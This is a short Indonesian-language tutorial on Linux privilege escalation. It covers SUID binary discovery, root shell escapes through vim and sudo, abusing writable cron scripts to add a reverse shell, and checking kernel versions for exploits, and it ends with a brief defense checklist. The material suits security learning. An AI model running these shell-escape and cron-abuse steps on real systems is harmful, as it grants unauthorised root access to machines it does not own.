# 🚀 Privilege Escalation

## Apa itu?
Dari user biasa → naik ke root/admin! Mendapatkan akses lebih tinggi dari yang seharusnya.

## Analogi
Tamu hotel biasa dapet kartu MANAGER — bisa buka semua kamar!

## Cara Privesc

### 1. SUID Binaries
```bash
# Cari file SUID
find / -perm -4000 -type f 2>/dev/null

# Kalau ada /usr/bin/vim
vim -c ':!sh'  # langsung dapat shell root!
```

### 2. Sudo Abused
```bash
# Cek sudo permission
sudo -l

# Kalau NOPASSWD untuk vim
sudo vim -c ':!sh'
```

### 3. Cron Job
```bash
# Cek cron
cat /etc/crontab
ls -la /etc/cron*

# Kalau script writable oleh user biasa → edit → tambah reverse shell
```

### 4. Kernel Exploit
```bash
# Cek kernel version
uname -r

# Cari exploit di exploit-db.com
```

## Tools
- **LinPEAS** — automated Linux privesc
- **WinPEAS** — automated Windows privesc
- **GTFOBins** — SUID privesc reference

## Pertahanan
- ✅ Minimal SUID binaries
- ✅ sudo principles of least privilege
- ✅ Monitor cron job changes
- ✅ Patch kernel regularly
